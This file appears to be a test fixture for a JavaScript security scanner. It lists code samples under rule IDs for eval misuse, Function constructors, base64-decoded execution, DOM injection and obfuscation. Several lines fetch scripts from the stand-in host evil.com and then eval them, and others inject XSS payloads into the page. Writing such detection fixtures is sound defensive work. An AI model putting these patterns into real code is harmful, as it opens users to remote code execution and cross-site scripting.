// SEC-JS-EVAL: Direct eval usage
eval("alert('xss')");
eval(userInput);

// SEC-JS-FUNCTION-CONSTRUCTOR: Function constructor
const fn = new Function("return " + userInput)();
new Function(userInput)();

// SEC-JS-SETTIMEOUT-STRING: setTimeout with string
setTimeout("alert('xss')", 1000);
setInterval("eval('malicious')", 5000);

// SEC-JS-DYNAMIC-IMPORT: Dynamic imports
import(userInput).then(module => module.default());
const module = await import(variable);

// SEC-JS-BASE64-EXEC: Base64 decode and execute
eval(atob("YWxlcnQoJ3hzcycp"));
const decoded = atob(encodedPayload);
eval(decoded);
new Function(atob(payload))();

// SEC-JS-CURL-WGET: Fetch and execute
fetch("http://evil.com/script.js")
  .then(r => r.text())
  .then(code => eval(code));

axios.get("http://evil.com/payload.js")
  .then(response => new Function(response.data)());

const xhr = new XMLHttpRequest();
xhr.open("GET", "http://evil.com/script.js");
xhr.onload = () => eval(xhr.responseText);
xhr.send();

// DOM-based execution
document.write("<script>alert('xss')</script>");
element.innerHTML = userInput;
element.outerHTML = "<img src=x onerror=alert(1)>";

// OBF-ENTROPY: High entropy string
const obfuscatedPayload = "¡¢£¤¥¦§¨©ª«¬®¯°±²³´µ¶·¸¹º»¼½¾¿ÀÁÂÃÄÅÆÇÈÉÊËÌÍÎÏÐÑÒÓÔÕÖ×ØÙÚÛÜÝÞßàáâãäåæçèéêëìíîïðñòóôõö÷øùúûüýþÿĀāĂăĄąĆćĈĉĊċČčĎďĐđĒēĔĕĖėĘęĚěĜĝĞğĠġĢģĤĥĦħĨĩĪīĬĭĮįİıĲĳĴĵĶķĸĹĺĻļĽľĿŀŁłŃńŅņŇňŉŊŋŌōŎŏŐőŒœŔŕŖŗŘřŚśŜŝŞşŠšŢţŤťŦŧŨũŪūŬŭŮůŰűŲųŴŵŶŷŸÿŹźŻżŽžƒǍǎǏǐǑǒǓǔǕǖǗǘǙǚǛǜǝǞǟǠǡǢǣǤǥǦǧǨǩǪǫǬǭǮǯǰǱǲǳǴǵǶǷǸǹǺǻǼǽǾǿȀȁȂȃȄȅȆȇȈȉȊȋȌȍȎȏȐȑȒȓȔȕȖȗȘșȚțȜȝȞȟȠȡȢȣȤȥȦȧȨȩȪȫȬȭȮȯȰȱȲȳȴȵȶȷȸȹȺȻȼȽȾȿɀɁɂɃɄɅɆɇɈɉɊɋɌɍɎɏ";